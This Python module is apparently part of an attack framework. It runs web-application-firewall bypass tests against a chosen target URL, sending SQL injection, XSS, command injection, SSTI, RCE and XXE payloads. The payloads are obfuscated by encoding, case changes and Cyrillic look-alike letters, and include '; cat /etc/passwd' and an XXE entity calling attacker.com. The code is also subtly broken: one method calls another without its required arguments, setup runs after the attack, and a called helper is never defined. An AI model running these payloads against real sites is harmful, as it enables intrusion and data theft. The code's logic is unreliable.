#!/usr/bin/env python3
"""
WAF Bypass Testing Module
Advanced Web Application Firewall bypass techniques and testing
"""

import asyncio
import time
import json
import random
import string
import base64
import urllib.parse
from typing import Dict, List, Any, Optional
import requests
from attacks.base_attack import BaseAttack

class WAFBypassTest(BaseAttack):
    """WAF Bypass Testing Framework"""
    
    def __init__(self):
        super().__init__()
        self.attack_type = "WAF Bypass Test"
        self.description = "Advanced Web Application Firewall bypass techniques and testing"
        self.severity = "High"
        self.category = "WAF Security"
    
    def get_name(self) -> str:
        """Return the name of the attack"""
        return self.attack_type
    
    def get_description(self) -> str:
        """Return the description of the attack"""
        return self.description
    
    def _execute_attack(self) -> None:
        """Execute the actual attack logic"""
        try:
            # Run the WAF bypass test
            asyncio.run(self.execute_attack())
            
            # Update stats
            self._update_stats()
            
            # Mark as completed
            self.is_running = False
            self.stats['end_time'] = time.time()
            
        except Exception as e:
            self._add_error(str(e))
            self.is_running = False
        
        # WAF bypass techniques
        self.bypass_techniques = {
            'encoding': [],
            'case_variation': [],
            'comment_injection': [],
            'parameter_pollution': [],
            'unicode_normalization': [],
            'chunked_encoding': [],
            'http_method_override': [],
            'header_injection': []
        }
        
        # Results tracking
        self.bypass_results = {
            'successful_bypasses': [],
            'waf_signatures_detected': [],
            'bypass_techniques_used': [],
            'vulnerabilities_exposed': []
        }
    
    def get_parameters(self) -> List[Dict[str, Any]]:
        """Get attack parameters"""
        return [
            {
                'name': 'target_url',
                'type': 'url',
                'label': 'Target URL',
                'description': 'URL of the target application protected by WAF',
                'required': True,
                'default': ''
            },
            {
                'name': 'waf_type',
                'type': 'select',
                'label': 'WAF Type',
                'description': 'Type of WAF to test against',
                'required': False,
                'options': [
                    {'value': 'auto', 'label': 'Auto-detect'},
                    {'value': 'cloudflare', 'label': 'Cloudflare'},
                    {'value': 'aws_waf', 'label': 'AWS WAF'},
                    {'value': 'akamai', 'label': 'Akamai'},
                    {'value': 'imperva', 'label': 'Imperva'},
                    {'value': 'f5', 'label': 'F5 BIG-IP'},
                    {'value': 'barracuda', 'label': 'Barracuda'},
                    {'value': 'generic', 'label': 'Generic WAF'}
                ],
                'default': 'auto'
            },
            {
                'name': 'attack_payloads',
                'type': 'multiselect',
                'label': 'Attack Payloads',
                'description': 'Types of attack payloads to test',
                'required': True,
                'options': [
                    {'value': 'sql_injection', 'label': 'SQL Injection'},
                    {'value': 'xss', 'label': 'Cross-Site Scripting (XSS)'},
                    {'value': 'command_injection', 'label': 'Command Injection'},
                    {'value': 'ldap_injection', 'label': 'LDAP Injection'},
                    {'value': 'xpath_injection', 'label': 'XPath Injection'},
                    {'value': 'xxe', 'label': 'XML External Entity (XXE)'},
                    {'value': 'ssti', 'label': 'Server-Side Template Injection'},
                    {'value': 'rce', 'label': 'Remote Code Execution'}
                ],
                'default': ['sql_injection', 'xss', 'command_injection']
            },
            {
                'name': 'bypass_techniques',
                'type': 'multiselect',
                'label': 'Bypass Techniques',
                'description': 'WAF bypass techniques to use',
                'required': True,
                'options': [
                    {'value': 'encoding', 'label': 'Character Encoding'},
                    {'value': 'case_variation', 'label': 'Case Variation'},
                    {'value': 'comment_injection', 'label': 'Comment Injection'},
                    {'value': 'parameter_pollution', 'label': 'Parameter Pollution'},
                    {'value': 'unicode_normalization', 'label': 'Unicode Normalization'},
                    {'value': 'chunked_encoding', 'label': 'Chunked Encoding'},
                    {'value': 'http_method_override', 'label': 'HTTP Method Override'},
                    {'value': 'header_injection', 'label': 'Header Injection'}
                ],
                'default': ['encoding', 'case_variation', 'comment_injection']
            },
            {
                'name': 'test_intensity',
                'type': 'select',
                'label': 'Test Intensity',
                'description': 'Intensity of bypass testing',
                'required': False,
                'options': [
                    {'value': 'low', 'label': 'Low (Basic bypasses)'},
                    {'value': 'medium', 'label': 'Medium (Standard bypasses)'},
                    {'value': 'high', 'label': 'High (Advanced bypasses)'},
                    {'value': 'extreme', 'label': 'Extreme (All possible bypasses)'}
                ],
                'default': 'medium'
            },
            {
                'name': 'custom_headers',
                'type': 'object',
                'label': 'Custom Headers',
                'description': 'Custom HTTP headers to include',
                'required': False,
                'default': {}
            },
            {
                'name': 'user_agent',
                'type': 'text',
                'label': 'User Agent',
                'description': 'Custom User-Agent string',
                'required': False,
                'default': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            }
        ]
    
    async def execute_attack(self, target: Dict[str, Any], params: Dict[str, Any]) -> Dict[str, Any]:
        """Execute WAF bypass testing"""
        try:
            self.is_running = True
            self.start_time = time.time()
            
            target_url = params.get('target_url', target.get('host', ''))
            waf_type = params.get('waf_type', 'auto')
            attack_payloads = params.get('attack_payloads', ['sql_injection', 'xss'])
            bypass_techniques = params.get('bypass_techniques', ['encoding', 'case_variation'])
            
            self.log_info(f"Starting WAF bypass test on: {target_url}")
            
            # Detect WAF type if auto-detect is selected
            if waf_type == 'auto':
                waf_type = await self._detect_waf_type(target_url, params)
            
            # Generate bypass payloads
            bypass_payloads = await self._generate_bypass_payloads(attack_payloads, bypass_techniques, waf_type)
            
            # Test bypass techniques
            test_results = {}
            
            for technique in bypass_techniques:
                technique_results = await self._test_bypass_technique(
                    target_url, technique, bypass_payloads, params
                )
                test_results[technique] = technique_results
            
            # Analyze results
            analysis_results = await self._analyze_bypass_results(test_results, waf_type)
            
            self.is_running = False
            
            return {
                'success': True,
                'waf_type_detected': waf_type,
                'bypass_results': self.bypass_results,
                'test_results': test_results,
                'analysis_results': analysis_results,
                'summary': self._generate_summary()
            }
            
        except Exception as e:
            self.log_error(f"WAF bypass test failed: {e}")
            return {
                'success': False,
                'error': str(e)
            }
    
    async def _detect_waf_type(self, target_url: str, params: Dict[str, Any]) -> str:
        """Detect WAF type by analyzing response headers and behavior"""
        try:
            headers = {
                'User-Agent': params.get('user_agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'),
                **params.get('custom_headers', {})
            }
            
            response = requests.get(target_url, headers=headers, timeout=10)
            
            # Check for WAF-specific headers
            waf_headers = {
                'cloudflare': ['cf-ray', 'cf-cache-status', 'cf-request-id'],
                'aws_waf': ['x-amzn-requestid', 'x-amzn-trace-id'],
                'akamai': ['x-akamai-transformed', 'x-akamai-request-id'],
                'imperva': ['x-imperva-request-id', 'x-imperva-rule'],
                'f5': ['x-f5-request-id', 'x-f5-trace-id'],
                'barracuda': ['x-barracuda-request-id', 'x-barracuda-trace-id']
            }
            
            for waf, header_list in waf_headers.items():
                if any(header in response.headers for header in header_list):
                    return waf
            
            # Check for generic WAF indicators
            if any(header.startswith('x-waf-') for header in response.headers):
                return 'generic'
            
            return 'generic'
            
        except Exception as e:
            self.log_error(f"WAF detection failed: {e}")
            return 'generic'
    
    async def _generate_bypass_payloads(self, attack_payloads: List[str], techniques: List[str], waf_type: str) -> Dict[str, List[str]]:
        """Generate bypass payloads for different attack types"""
        payloads = {}
        
        for attack_type in attack_payloads:
            payloads[attack_type] = []
            
            # Base payloads for each attack type
            base_payloads = self._get_base_payloads(attack_type)
            
            for payload in base_payloads:
                for technique in techniques:
                    bypassed_payload = await self._apply_bypass_technique(payload, technique, waf_type)
                    payloads[attack_type].append(bypassed_payload)
        
        return payloads
    
    def _get_base_payloads(self, attack_type: str) -> List[str]:
        """Get base payloads for attack type"""
        payloads = {
            'sql_injection': [
                "' OR '1'='1' --",
                "'; DROP TABLE users; --",
                "' UNION SELECT 1,user(),database() --",
                "' OR 1=1 --",
                "admin'--"
            ],
            'xss': [
                "<script>alert('XSS')</script>",
                "javascript:alert('XSS')",
                "<img src=x onerror=alert('XSS')>",
                "<svg onload=alert('XSS')>",
                "';alert('XSS');//"
            ],
            'command_injection': [
                "; ls -la",
                "| whoami",
                "&& id",
                "; cat /etc/passwd",
                "`whoami`"
            ],
            'ldap_injection': [
                "*)(uid=*",
                "*)(|(uid=*",
                "*)(|(objectClass=*",
                "*)(|(cn=*",
                "*)(|(mail=*"
            ],
            'xpath_injection': [
                "' or '1'='1",
                "' or 1=1 or ''='",
                "' or '1'='1' or '1'='1",
                "' or '1'='1' or '1'='1' or '1'='1",
                "' or '1'='1' or '1'='1' or '1'='1' or '1'='1"
            ],
            'xxe': [
                "<?xml version='1.0'?><!DOCTYPE root [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><root>&xxe;</root>",
                "<?xml version='1.0'?><!DOCTYPE root [<!ENTITY xxe SYSTEM 'http://attacker.com/steal'>]><root>&xxe;</root>"
            ],
            'ssti': [
                "{{7*7}}",
                "{{config}}",
                "{{''.__class__.__mro__[2].__subclasses__()}}",
                "<%=7*7%>",
                "#{7*7}"
            ],
            'rce': [
                "system('id')",
                "exec('whoami')",
                "shell_exec('ls')",
                "passthru('id')",
                "eval('system(\"id\")')"
            ]
        }
        
        return payloads.get(attack_type, [])
    
    async def _apply_bypass_technique(self, payload: str, technique: str, waf_type: str) -> str:
        """Apply bypass technique to payload"""
        if technique == 'encoding':
            return self._apply_encoding_bypass(payload, waf_type)
        elif technique == 'case_variation':
            return self._apply_case_variation(payload)
        elif technique == 'comment_injection':
            return self._apply_comment_injection(payload)
        elif technique == 'parameter_pollution':
            return self._apply_parameter_pollution(payload)
        elif technique == 'unicode_normalization':
            return self._apply_unicode_normalization(payload)
        elif technique == 'chunked_encoding':
            return self._apply_chunked_encoding(payload)
        elif technique == 'http_method_override':
            return self._apply_http_method_override(payload)
        elif technique == 'header_injection':
            return self._apply_header_injection(payload)
        else:
            return payload
    
    def _apply_encoding_bypass(self, payload: str, waf_type: str) -> str:
        """Apply character encoding bypass techniques"""
        bypassed = payload
        
        # URL encoding
        if random.random() > 0.5:
            bypassed = urllib.parse.quote(bypassed)
        
        # Double URL encoding
        if random.random() > 0.7:
            bypassed = urllib.parse.quote(urllib.parse.quote(bypassed))
        
        # HTML entity encoding
        if random.random() > 0.6:
            bypassed = bypassed.replace('<', '&lt;').replace('>', '&gt;')
        
        # Unicode encoding
        if random.random() > 0.8:
            bypassed = bypassed.encode('unicode_escape').decode('ascii')
        
        # Base64 encoding
        if random.random() > 0.9:
            bypassed = base64.b64encode(bypassed.encode()).decode()
        
        return bypassed
    
    def _apply_case_variation(self, payload: str) -> str:
        """Apply case variation bypass"""
        # Random case variation
        result = ""
        for char in payload:
            if char.isalpha() and random.random() > 0.5:
                result += char.upper() if char.islower() else char.lower()
            else:
                result += char
        return result
    
    def _apply_comment_injection(self, payload: str) -> str:
        """Apply comment injection bypass"""
        # SQL comment injection
        if "'" in payload or '"' in payload:
            return payload.replace("'", "'/**/").replace('"', '"/**/')
        
        # HTML comment injection
        if '<' in payload and '>' in payload:
            return payload.replace('<', '<!--').replace('>', '-->')
        
        return payload
    
    def _apply_parameter_pollution(self, payload: str) -> str:
        """Apply parameter pollution bypass"""
        # Add duplicate parameters
        return f"{payload}&param1=value1&param1=value2"
    
    def _apply_unicode_normalization(self, payload: str) -> str:
        """Apply unicode normalization bypass"""
        # Replace common characters with unicode equivalents
        replacements = {
            'a': 'а',  # Cyrillic 'a'
            'e': 'е',  # Cyrillic 'e'
            'o': 'о',  # Cyrillic 'o'
            'p': 'р',  # Cyrillic 'p'
            'c': 'с',  # Cyrillic 'c'
            'x': 'х',  # Cyrillic 'x'
            'y': 'у',  # Cyrillic 'y'
        }
        
        result = payload
        for ascii_char, unicode_char in replacements.items():
            if random.random() > 0.7:
                result = result.replace(ascii_char, unicode_char)
        
        return result
    
    def _apply_chunked_encoding(self, payload: str) -> str:
        """Apply chunked encoding bypass"""
        # This would be handled at the HTTP level
        return payload
    
    def _apply_http_method_override(self, payload: str) -> str:
        """Apply HTTP method override bypass"""
        # Add method override headers
        return payload
    
    def _apply_header_injection(self, payload: str) -> str:
        """Apply header injection bypass"""
        # Inject payload into headers
        return payload
    
    async def _test_bypass_technique(self, target_url: str, technique: str, payloads: Dict[str, List[str]], params: Dict[str, Any]) -> Dict[str, Any]:
        """Test specific bypass technique"""
        results = {
            'technique': technique,
            'tests_performed': 0,
            'successful_bypasses': 0,
            'failed_bypasses': 0,
            'bypass_details': []
        }
        
        headers = {
            'User-Agent': params.get('user_agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'),
            **params.get('custom_headers', {})
        }
        
        for attack_type, payload_list in payloads.items():
            for payload in payload_list:
                try:
                    # Test GET request
                    response = requests.get(
                        target_url,
                        params={'q': payload},
                        headers=headers,
                        timeout=10
                    )
                    
                    # Test POST request
                    post_response = requests.post(
                        target_url,
                        data={'q': payload},
                        headers=headers,
                        timeout=10
                    )
                    
                    results['tests_performed'] += 2
                    
                    # Check if bypass was successful
                    if self._is_bypass_successful(response, post_response, payload):
                        results['successful_bypasses'] += 1
                        results['bypass_details'].append({
                            'attack_type': attack_type,
                            'payload': payload,
                            'method': 'GET/POST',
                            'status_code': response.status_code,
                            'response_length': len(response.text)
                        })
                        self.bypass_results['successful_bypasses'].append({
                            'technique': technique,
                            'attack_type': attack_type,
                            'payload': payload
                        })
                    else:
                        results['failed_bypasses'] += 1
                
                except Exception as e:
                    self.log_error(f"Bypass test failed: {e}")
                    results['failed_bypasses'] += 1
        
        return results
    
    def _is_bypass_successful(self, get_response, post_response, payload: str) -> bool:
        """Determine if bypass was successful"""
        # Check for error pages that might indicate WAF blocking
        error_indicators = [
            'blocked', 'forbidden', 'access denied', 'security violation',
            'waf', 'firewall', '403', '406', '413', '414'
        ]
        
        # Check if payload appears in response (potential successful injection)
        response_text = (get_response.text + post_response.text).lower()
        payload_lower = payload.lower()
        
        # If payload is in response and no error indicators, likely successful
        if payload_lower in response_text:
            return not any(indicator in response_text for indicator in error_indicators)
        
        # If no error indicators and reasonable response length, might be successful
        if not any(indicator in response_text for indicator in error_indicators):
            return len(response_text) > 100  # Reasonable response length
        
        return False
    
    async def _analyze_bypass_results(self, test_results: Dict[str, Any], waf_type: str) -> Dict[str, Any]:
        """Analyze bypass test results"""
        total_tests = sum(result['tests_performed'] for result in test_results.values())
        total_successful = sum(result['successful_bypasses'] for result in test_results.values())
        total_failed = sum(result['failed_bypasses'] for result in test_results.values())
        
        # Calculate bypass success rate
        success_rate = (total_successful / total_tests * 100) if total_tests > 0 else 0
        
        # Determine most effective techniques
        technique_effectiveness = {}
        for technique, results in test_results.items():
            if results['tests_performed'] > 0:
                effectiveness = (results['successful_bypasses'] / results['tests_performed']) * 100
                technique_effectiveness[technique] = effectiveness
        
        # Generate recommendations
        recommendations = self._generate_bypass_recommendations(technique_effectiveness, waf_type)
        
        return {
            'total_tests': total_tests,
            'successful_bypasses': total_successful,
            'failed_bypasses': total_failed,
            'success_rate': success_rate,
            'technique_effectiveness': technique_effectiveness,
            'most_effective_technique': max(technique_effectiveness, key=technique_effectiveness.get) if technique_effectiveness else None,
            'recommendations': recommendations
        }
    
    def _generate_bypass_recommendations(self, technique_effectiveness: Dict[str, float], waf_type: str) -> List[str]:
        """Generate bypass recommendations based on results"""
        recommendations = []
        
        if technique_effectiveness:
            most_effective = max(technique_effectiveness, key=technique_effectiveness.get)
            recommendations.append(f"Most effective bypass technique: {most_effective}")
        
        if waf_type != 'generic':
            recommendations.append(f"WAF-specific bypasses for {waf_type} should be tested")
        
        recommendations.extend([
            "Test with different HTTP methods (GET, POST, PUT, DELETE)",
            "Try different parameter names and values",
            "Test with various User-Agent strings",
            "Use different encoding techniques",
            "Test with different content types"
        ])
        
        return recommendations
    
    def _generate_summary(self) -> Dict[str, Any]:
        """Generate test summary"""
        total_bypasses = len(self.bypass_results['successful_bypasses'])
        
        return {
            'total_bypasses_found': total_bypasses,
            'waf_signatures_detected': len(self.bypass_results['waf_signatures_detected']),
            'techniques_used': len(self.bypass_results['bypass_techniques_used']),
            'vulnerabilities_exposed': len(self.bypass_results['vulnerabilities_exposed']),
            'risk_level': 'High' if total_bypasses > 5 else 'Medium' if total_bypasses > 0 else 'Low'
        }
    
    def get_results(self) -> Dict[str, Any]:
        """Get attack results"""
        return {
            'success': True,
            'bypass_results': self.bypass_results,
            'summary': self._generate_summary(),
            'recommendations': self._generate_recommendations()
        }
